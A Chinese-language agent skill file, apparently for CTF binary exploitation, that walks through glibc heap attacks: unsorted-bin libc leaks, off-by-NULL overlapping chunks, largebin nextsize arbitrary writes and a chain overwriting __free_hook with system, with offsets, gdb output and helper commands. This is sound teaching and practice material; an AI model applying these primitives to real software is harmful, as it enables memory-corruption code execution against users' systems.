---
name: pwn-heap-unsorted-largebin
title: "大堆三件套：Unsorted Leak / Off-by-NULL 重叠 / Largebin Attack"
category: binary-pwn
stages: [exploitation, verification]
triggers: [unsorted bin, largebin, off-by-null, einherjar, spirit, overlapping chunk, unlink, nextsize, free_hook]
summary: "把大堆的三条稳定原语落到可执行的数字上：unsorted 泄露（fd/bk 指向 main_arena+0x60）、off-by-NULL 造重叠（size 清低字节 + prev_size 对齐前块真实 size）、largebin 的 nextsize 链任意写；每条都给 glibc 版本门槛与 abort 判读。"
offline_ready: true
author: 4nubisr00t
license: Apache-2.0
version: "1.0.0"
os_support: [wsl, linux, windows]
requires_bins: [python3, gdb, pwndbg, readelf, checksec, one_gadget]
required_mcp_tools: [re-mcp, ghidra-reva-mcp, kali-mcp, canvas_upsert_node, canvas_group_nodes]
examples:
  - "0x430 chunk 超过 tcache 上限 0x410，free 后直接进 unsorted，show 读到 fd=bk=0x7ffff7fc4be0（main_arena 0x7ffff7fc4b80 + 0x60）→ libc_base=0x7ffff7dd8000；helper.py largebin-index --size 0x430 判 [96] largebin[0xc00]，随后用重叠把 tcache fd 指到 2.31 的 __free_hook=+0x1eeb28"
  - "off-by-NULL：victim size 0x121 清低字节为 0x100，prev_size 写 0x430（前块真实 size），free(victim) 合并回 0x555555559290；helper.py offbyone --mode einherjar 判 feasible，再 tcache poisoning 到 __free_hook"
---

# 大堆三件套：Unsorted Leak / Off-by-NULL 重叠 / Largebin Attack (`pwn-heap-unsorted-largebin`)

> 一句话：**大堆题只有三种"能反复用"的东西——unsorted 的 fd/bk 泄露、清一个字节换来的重叠、以及 largebin 的 nextsize 链任意写。** 其余的（double free、tcache poison）都是这三样之后的事。

## 0. 判据表：现在该不该往下走

| 手上的状态 | 能否往下走 | 缺的那一件 |
| --- | --- | --- |
| 只知道 chunk 大小、还没看到 fd/bk 实际值 | ✗ | `bins` 里 `unsorted_chunks(av)` 的地址与 chunk 的 fd/bk 是否相等 |
| 泄露到 `0x7f..` 但不知是哪一段（main_arena / libc 段 / 栈） | ✗ | 减 `main_arena+0x60` 的偏移，落到 0x…000 才算基址 |
| 有 off-by-NULL 但没算清"清哪个字节、prev_size 填多少" | ✗ | `offbyone` 的 `clipped` 与 `prev_size` 两个数 |
| 清 0 后 `prev_size` 与"glibc 相信的前块大小"不一致 | ✗ | 会被 `corrupted size vs. prev_size while consolidating` 直接带走 |
| 有重叠 chunk + 可控 fd 写 | ✓ | —（转 tcache poison 或 unsorted attack） |
| 目标 glibc ≥ 2.30 还想改 `largebin->bk->fd` | ✗ | 补丁已封死，改用 `bk_nextsize/fd_nextsize`，且要两个 largebin |
| 目标 glibc ≥ 2.34 还想打 `__free_hook` | ✗ | hook 已无调用点，转 `pwn-heap-fsop-iofile` |
| 有重叠但没有稳定的"下一次 malloc 返回重叠块"的布局 | ✗ | 用 `gdb-script` 的 `hea_audit` 断言 prev_size 链 |

## 1. Unsorted Bin Leak：先拿到 libc 基址

### 1.1 静态怎么认

反编译里认三样：`malloc` 的 size 来自输入且能到 `> 0x400`（tcache 上限 0x410，超过才可能进 unsorted）；`free` 后仍能读该 chunk 的接口（`show`/`view`/`printf("%s")`）；以及**是否存在 `calloc`**——`calloc` 会跳过 tcache，是免打满 tcache 的捷径。

判据：**能读到 freed chunk 前 16 字节**（prev_size/size 之后就是 fd/bk），lot 就在这 16 字节里。

### 1.2 动态怎么证

```bash
python3 scripts/helper.py gdb-script --chunk 0x5555555592a0 --bin 0x7ffff7fc4be0 \
        --arena 0x7ffff7fc4b80 --out artifacts/heap_audit.gdb
gdb -q ./pwn -x artifacts/heap_audit.gdb     # 跑完 add/free 后 Ctrl-C
```

真实回显（2.31，Ubuntu 20.04）：

```
pwndbg> bins
unsorted bin
all: 0x5555555592a0 —▸ 0x7ffff7fc4be0 (unsorted_chunks(av)) ◂— 0x5555555592a0
pwndbg> x/4gx 0x5555555592a0
0x5555555592a0: 0x0000000000000000  0x0000000000000431
0x5555555592b0: 0x00007ffff7fc4be0  0x00007ffff7fc4be0
```

两个 `0x7ffff7fc4be0` 就是 `main_arena + 0x60`；`libc_base = 0x7ffff7fc4be0 - 0x1ecbe0 = 0x7ffff7dd8000`。

### 1.3 数字怎么记

- `libc_base = leak - (main_arena_off + 0x60)`；2.31 的 `main_arena_off = 0x1ecb80`。
- 泄露低 12 位必须是 `0xbe0`（`main_arena` 尾数 + 0x60）；不是就说明读到的是别的 bin 或栈地址。
- 落盘格式：`leak=0x7ffff7fc4be0 base=0x7ffff7dd8000 off=0x1ecbe0 src=bins`。

### 1.4 打满 tcache 的三种写法

| 写法 | 代价 | 适用 |
| --- | --- | --- |
| 同一 size `free` 8 次（多申请 7 个同 size 的 padding） | 7 次 alloc/free | 只在 size ≤ 0x410 时需要；> 0x410 直接进 unsorted |
| 直接用 `calloc` 申请泄露载体 | 0 次额外操作 | 样本里有 calloc 入口 |
| 先申请一个 `0x420` 把 tcache 里那个 bin 挤出去 | 看分配器实现 | 只有一条 free 路径的样本 |

判据：size > 0x410（tcache 上限）时 **不需要**打满，`free` 后 `bins` 直接出现 `unsorted bin` 那一行；size ≤ 0x410 时还要看到 `tcachebins` 对应 size 的计数等于 7。

## 2. Off-by-One / Off-by-NULL：一个字节换一块重叠

### 2.1 静态怎么认

反编译里认 `read(0, buf, size + 1)`、`buf[size] = 0`、`strncpy(dst, src, n)` 后手动补 `\0`、以及 `for (i = 0; i <= n; i++)` 的 `<=`。三者任一 + `buf` 是堆块，就是 off-by-NULL。

判据：**能写满 user 长度再多 1 字节**，且第 n+1 个字节由程序写成 0（不是随输入）。

### 2.2 清 0 之后 glibc 相信什么

`size & ~0xff` 会同时清掉 `PREV_INUSE`。这不是副作用，是**主要副作用**：

```
清前： victim.size = 0x121   （chunk 0x120，PREV_INUSE=1，前块在用）
清后： victim.size = 0x100   （chunk 0x100，PREV_INUSE=0，glibc 认为前块空闲）
```

于是 glibc 会去读 `victim.prev_size` 当"前块大小"。所以 `prev_size` 只能填两个值之一：

1. **前块真实 size**（前块会被 free 进 unsorted，走 Einherjar → 合并回前块）；
2. **伪造 chunk 的 size**（伪造 chunk 摆在 `victim - prev_size`，2.29+ 要求它等于该 size，否则 abort）。

`helper.py offbyone` 把这两条路分开算：

```bash
python3 scripts/helper.py offbyone --size 0x121 --prev-size 0x430 --req-size 0x428 \
        --write-len 0x429 --prev-chunk-size 0x430 --target 0x5555555596c0 --mode einherjar
```

真实回显（节选）：

```
size    : 0x121 → 0x100（丢 0x21）  prev_size=0x430
write   : NUL 落在 user+0x428（源 chunk 申请 0x428 时）
checks  :
  [PASS   ] 清 0 后仍是合法 chunk size     0x121 & ~0xff = 0x100（MINSIZE 0x20，对齐 0x10）
  [PASS   ] prev_size == 前块真实 size    前块 size = 0x430，victim 的 prev_size = 0x430
  [PASS   ] 伪造 chunk 16 对齐            0x555555559290 % 0x10 = 0x0
  [PASS   ] 写入长度够到 size 字段低字节     需要写 0x429 字节（含 NUL），实给 0x429
einherj : fake chunk @ 0x555555559290（size 槽 0x555555559298）
verdict : 可行
```

### 2.3 数字怎么记

- 写入偏移 = **源 chunk 的 user 长度**（不是 size）。`req=0x428` → NUL 落在 `user+0x428`。
- `clipped = size & ~0xff`；`dropped = size - clipped`，要 ≥ 0x20 才有可用的重叠区。
- `fake_chunk = victim - prev_size`，必须 16 对齐且落在堆内。
- go / rust 题型额外一条：`clipped % 0x100 == 0`。把 `size` 布局成 `0x100*k + 0x1`（如 `0x101/0x201/0x301`）时清 0 是"无变化"的，
  真正能改的是 `0x111/0x121/0x1?1` 这类——**先让 victim 的前块凑到 0x100 的整数倍**，不然 `prev_size` 凑不出合法 chunk。

### 2.4 重叠之后：`hea_audit` 三条断言

```
[PASS] prev_size_chain  0x5555555596c0->prev_size=0x430 应等于 0x555555559290 的 size 0x430
[PASS] in_unsorted      0x555555559290 的 fd/bk 都指向 bin header（该 bin 只有它一个）
[FAIL] size_align       size 0x100 % 0x10 = 0x0        ← 这条过了才对
```

`prev_size_chain` 是 2.29+ 最容易翻车的一条：清 0 后 victim 的 `prev_size` 必须**逐字节**等于前块 size。

## 3. Largebin Attack：从 `bk->fd` 到 `nextsize` 链

### 3.1 静态怎么认

样本里要有"能 free 进 largebin 的大块"（size ≥ 0x400）+ "能改 free chunk 的 bk" 的写原语（UAF edit / 重叠）。判据是 `bins` 里出现 `largebin[0x...]` 那一段并且其中 chunk 的 `fd_nextsize/bk_nextsize` 非空。

先用 helper 认档：

```bash
python3 scripts/helper.py largebin-index --size 0x420
```
```
size    : 0x420   profile=64  (MALLOC_ALIGNMENT=0x10)
bin     : [64] largebin[0x400]
range   : 0x400 .. 0x430   (span 0x30, step 0x30, 4 个 size)
source  : glibc malloc.c largebin_index_64
```

### 3.2 三代打法

| 代 | 手法 | 前提 | 结果 |
| --- | --- | --- | --- |
| ≤2.28 | unsorted bin attack：改 `victim->bk = target - 0x10`，再 malloc 走 unsorted | unsorted 里有块 | `*(target) = unsorted_chunks(av)` |
| ≤2.29 | 同上但被 `bck->fd != victim` 校验拦住 | — | `malloc(): corrupted unsorted chunks` |
| 2.23~2.29 | 经典 largebin attack：改 `victim->bk = target - 0x10`，再插一个更大的 chunk | 目标 bin 里已有块 | `*(target) = victim` |
| **2.30+** | 补丁把 `bk->fd` 写法封死（插入时校验 `fwd->bk == bck`） | — | 改 `bk` 会被 `malloc(): invalid size (unsorted)` 或直接 abort |
| **2.30+ 正路** | 改 `victim->bk_nextsize` / `fd_nextsize`，需要**两个 largebin**且先插入一个更大的 chunk | 两个不同 size 的 largebin | `*(target) = victim` 或 `*(target+8) = victim` |

2.30+ 的关键顺序（写成可执行的四步）：

1. 把 `A`（size 0x430）和 `B`（size 0x440）都 free 进 largebin，**B 的 size 更大**，所以 B 在链头。
2. 通过 UAF/重叠改 `A->bk_nextsize = target - 0x20`、`A->fd_nextsize = A`（保持自环）。
3. 再 free 一个 `C`，size 落在 0x430 与 0x440 之间（如 0x438）→ 插入时走 nextsize 链的比较分支。
4. 插入代码把 `A` 的 nextsize 指针链到 `C`，于是 `*(target - 0x20 + 0x20) = A`，即 `*(target) = A`。

判据：**`target` 处被写成 victim 的堆地址**（不是 libc 地址）；这个堆地址之后可作为 tcache/fastbin 的 fd 伪造源。

### 3.3 三条 abort 的判读

| 报错 | 触发点 | 现在该改什么 |
| --- | --- | --- |
| `malloc(): invalid size (unsorted)` | unsorted 取出时校验 `size <= 2*SIZE_SZ` 或 `size > av->system_mem` | 被改的 chunk `size` 非法：别动 size，只动 fd/bk |
| `corrupted size vs. prev_size while consolidating` | `_int_free` 向后合并前比 `chunksize(p) != prevsize` | `prev_size` 与前块真实 size 不一致（2.29+ 新校验） |
| `malloc(): invalid next size (unsorted)` | unsorted 里 `next_chunk` 的 size 校验（`chunksize(next) <= 2*SIZE_SZ` 或 `>= av->system_mem`） | 你踩到了下一个 chunk 的 size；布局要让 `victim + size` 落在合法 chunk 头上 |
| `malloc(): corrupted top size` | top chunk 的 size 被写坏 | 溢出写多了，收到 `top - 0x10` 以内 |

### 3.4 数字怎么记

- largebin 的 `fd_nextsize/bk_nextsize` 在 `chunk + 0x20 / 0x28`（`fd/bk` 在 `0x10/0x18`）。
- 2.30+ 的写点是 `fwd->bk_nextsize` 与 `bck->fd_nextsize` 两条，落点分别是 `target` 与 `target + 8`。
- 记录格式：`attack=largebin_nextsize bin=96 victim=0x55555555a2a0 target=0x7ffff7fc6b28 write=*(target)=victim`。

## 4. House of Einherjar 与 House of Spirit

### 4.1 Einherjar（2.29+ 必过两道校验）

```
1) chunksize(fake) == prev_size(victim)          → 否则 corrupted size vs. prev_size while consolidating
2) fake->fd->bk == fake && fake->bk->fd == fake  → 否则 corrupted double-linked list
```

第 2 条不一定要自己造：**先 free 前块进 unsorted**，单元素时 `fd == bk == unsorted_chunks(av)`，两条自动成立（helper 的 `unlink --bin-addr` 就干这个判定）。第 1 条只能靠"prev_size 写对"。

### 4.2 Spirit（把栈/全局区的伪块交回分配器）

`free(ptr)` 前 glibc 会校验：`ptr` 16 对齐；`ptr` 的 `size` 字段对齐且在 `[MINSIZE, av->system_mem]`；落进的 bin（fastbin/tcache）索引必须与 size 一致；2.29+ 还要 `chunksize <= global_max_fast`（走 fastbin 时）。所以 Spirit 的三个数固定为：`fake_size = 0x__`（对齐）、`fake_size <= 0x80`（fastbin 上限）、`next_chunk = ptr + size` 处的 size 也必须可用。

判据：`free` 之后 `bins`/`tcachebins` 里出现你伪造的地址，才算成功；只看到程序没崩不算。

## 5. glibc 差异矩阵（与 SPEC §6 一致）

| 版本 | 关键变化 | 对大堆利用的后果 |
| --- | --- | --- |
| 2.23 | 无 tcache；`__free_hook`/`__malloc_hook` 在；无 vtable 校验 | unsorted attack 可用；largebin 改 `bk->fd` 可用；unlink 只两条检查 |
| 2.26 | 引入 tcache（64 bin / 每 bin 7 个） | 大块泄露要先打满 tcache |
| 2.27 | tcache 无 key、无 safe-linking | double free 直接可用 |
| 2.29 | tcache 加 `key`；unsorted attack 加 `bck->fd != victim`；`unlink_chunk` 加 size vs prev_size | unsorted attack 报废；Einherjar 必须对上 prev_size |
| 2.30 | largebin 插入路径补 `fwd->bk == bck` 校验 | 经典 largebin attack（改 `bk`）报废 |
| 2.31 | 无 safe-linking，hooks 仍在 | `__free_hook` + tcache poisoning 最短 |
| 2.32 | Safe-Linking 上线 | 写 `fd` 前先算 `(pos>>12)^ptr` |
| 2.34 | 移除 hooks 语义 | 转 FSOP / `_IO_list_all` / `setcontext` |
| 2.35 | `_IO_wfile_jumps` + `_wide_data` 成主力 | 大堆只负责给"能伪造一个 0x200 块"的能力 |
| 2.39 / 2.42 | 内部步进有改动、断言更密 | 落点先 `b _IO_wfile_overflow` 复核 |

架构差异：

- x86-64：`size` 8 字节、`fd/bk` 各 8；`largebin_index_64`，`MALLOC_ALIGNMENT=0x10`。
- i386：`size` 4 字节、`fd` 在 0x8、`bk` 在 0xc；`MALLOC_ALIGNMENT=0x8` → 走 `largebin_index_32_big`（`helper.py --bits 32big`）。
  只有 ABI 把 long double 对齐到 16 的 32 位构建才用 `largebin_index_32`。
- AArch64：布局与 x86-64 同（8 字节字段）；gadget 用 `ldp/br`，但堆算法完全一致。

## 6. 上游衔接：消费 `handoff.json`

```python
import json
h = json.load(open("artifacts/handoff.json"))
dangers = {d["symbol"]: d for d in h["imports"]["dangers"]}
assert "malloc" in dangers and "free" in dangers          # 没有分配器接口就不是堆题
relro = h["protections"]["relro"]                          # full 时 GOT 写不动 → 只能打 hook/FSOP
plt_idx = dangers["free"].get("plt_index")                 # 可能是 "?"（ifunc），代码里要 isinstance 守卫
```

读法约定：地址一律 `int(x, 16)`；`plt_index` 可能是字符串 `"?"`；`libc_hint.needed` 只说明依赖，不给版本——版本仍要靠泄露低 12 位反推或 `libc-database`。

没有交接包时的最小自补：

```bash
checksec --file=./pwn                 # RELRO/PIE/canary/NX
readelf -sW ./pwn | grep -E ' (malloc|free|read|write)@'   # 分配器与 IO 接口
gdb -q ./pwn -ex 'b malloc' -ex 'commands' ... -ex 'end'   # 记下每次 size 与返回地址
```

## 7. 画布记录：利用链落点

```python
canvas_upsert_node(node_id="ev_unsorted_leak_7fc4be0", title="证据：unsorted fd/bk = main_arena+0x60",
    kind="evidence",
    summary="0x430 chunk 打满 tcache 后 free，show 读到 fd=bk=0x7ffff7fc4be0；减 0x1ecbe0 得 libc_base=0x7ffff7dd8000。",
    parent_ids=["cap_heap_menu"], edge_label="leaks",
    address="0x5555555592a0",
    extracted_data=[{"label": "leak", "value": "0x7ffff7fc4be0", "note": "bins 里 unsorted_chunks(av) 同一地址"},
                    {"label": "libc_base", "value": "0x7ffff7dd8000", "note": "0x7ffff7fc4be0-0x1ecbe0"},
                    {"label": "main_arena", "value": "0x7ffff7fc4b80", "note": "base+0x1ecb80"}],
    evidence_path="artifacts/heap_audit.gdb.log")

canvas_upsert_node(node_id="cap_offbyone_overlap_100", title="能力：off-by-NULL → 0x100 重叠块",
    kind="capability",
    summary="victim size 0x121 清低字节 → 0x100，prev_size 写 0x430 与前块真实 size 对齐，free 后合并回 0x555555559290。",
    parent_ids=["ev_unsorted_leak_7fc4be0"], edge_label="escalates",
    address="0x5555555596c0",
    extracted_data=[{"label": "clipped", "value": "0x100", "note": "0x121 & ~0xff"},
                    {"label": "write_off", "value": "0x428", "note": "源 chunk user 长度"},
                    {"label": "prev_size", "value": "0x430", "note": "前块真实 size（unsorted 单元素）"},
                    {"label": "fake_chunk", "value": "0x555555559290"}],
    evidence_path="artifacts/offbyone.json")

canvas_upsert_node(node_id="act_freepoison_hook", title="动作：重叠块 → tcache poison → __free_hook",
    kind="action",
    summary="用重叠块改被 tcache 摘出 chunk 的 fd 为 __free_hook=libc+0x1eeb28，申请到 hook 后写 system，free('/bin/sh')。",
    parent_ids=["cap_offbyone_overlap_100"], edge_label="pivots",
    address="0x7ffff7fc6b28",
    extracted_data=[{"label": "free_hook", "value": "0x7ffff7fc6b28", "note": "base+0x1eeb28"},
                    {"label": "system", "value": "0x7ffff7e2d410", "note": "base+0x55410"},
                    {"label": "guard", "value": "safe-linking off", "note": "2.31 无 PROTECT_PTR"}],
    evidence_path="artifacts/exp.py")

canvas_group_nodes(group_id="grp_chain_unsorted_largebin", title="利用链：unsorted → overlap → hook",
    summary="泄露拿基址、off-by-NULL 拿重叠、tcache poison 拿执行流；三段的数字与 abort 判读都在节点里。",
    member_ids=["ev_unsorted_leak_7fc4be0", "cap_offbyone_overlap_100", "act_freepoison_hook"],
    parent_ids=["bin_pwn_401000"], collapsed_default=True)
```

边只四种：`leaks`（泄露→基址）、`escalates`（泄露→重叠）、`pivots`（重叠→执行流）、`refutes`（abort 否定某条链）。

## 8. 坑点自查

| 现象 | 根因 | 处置 |
| --- | --- | --- |
| `free` 后 `bins` 里看不到 unsorted，只有 `tcachebins` 计数 +1 | size ≤ 0x410 且 tcache 没满 | 先打满该 size 的 tcache（7 个），或换 `> 0x410` 的块 |
| 泄露值低 12 位不是 `0xbe0` | 读到的是 largebin 的 `fd_nextsize` 或栈地址 | 只认"fd == bk == 同一个 0x7f 地址"的那次泄露 |
| `corrupted size vs. prev_size while consolidating` | `prev_size` 与前块真实 size 不等 | `offbyone --prev-chunk-size` 对一遍；差 0x10 就是漏算了 chunk 头 |
| `malloc(): invalid next size (unsorted)` | 清 0 后 `victim + clipped` 落到了用户数据中间，size 读到垃圾 | 保证 `victim + clipped` 处的 16 字节是你自己写的合法 size |
| `malloc(): memory corruption` 在 largebin 插入时 | 改了 `bk` 而不是 `bk_nextsize`（2.30+） | 换 nextsize 链，且 bin 里必须已有更大的 chunk |
| 重叠后 `malloc` 拿回同一地址两次，但第二次写入无效 | 两次申请被 tcache 命中同一个 key | 检查 tcache `key` 字段（2.29+），必要时先清 key |
| `one_gadget` 全不满足 | 本地 libc ≠ 远端 | 用泄露反推的版本重取 gadget；不要用本机 `/lib` 的 |
| `hea_audit` 报 `bin_eq_arena60` FAIL | `--arena` 传成了 unsorted header 而不是 `main_arena` | `--arena = bin - 0x60` |

## 9. 验收清单（逐条可判定）

- [ ] 泄露值成对出现（`fd == bk`）且低 12 位为 `0xbe0`，`libc_base` 落在 0x…000
- [ ] `helper.py largebin-index` 给出的 bin 号与 `pwndbg bins` 里显示的分段一致
- [ ] `offbyone --mode einherjar` 或 `--mode overlap` 返回 `rc=0`，且 `failed` 为空
- [ ] `prev_size` 与"前块真实 size"逐字节相等（`hea_audit` 的 `prev_size_chain` 全 PASS）
- [ ] 至少一次 `malloc` 返回的 user 地址落在另一个仍在用的 chunk 内部（地址区间可打印验证）
- [ ] 2.30+ 目标上，写点用的是 `bk_nextsize/fd_nextsize` 而不是 `bk`
- [ ] abort 判读表里三条报错都有对应的"现在该改什么"，且实战中没再复现
- [ ] 目标 glibc ≥ 2.34 时已转 `pwn-heap-fsop-iofile`，不再尝试 `__free_hook`
- [ ] `artifacts/` 里有 `heap_audit.gdb` + 一次 `bins` 回显 + `offbyone --json` 三份文本证据
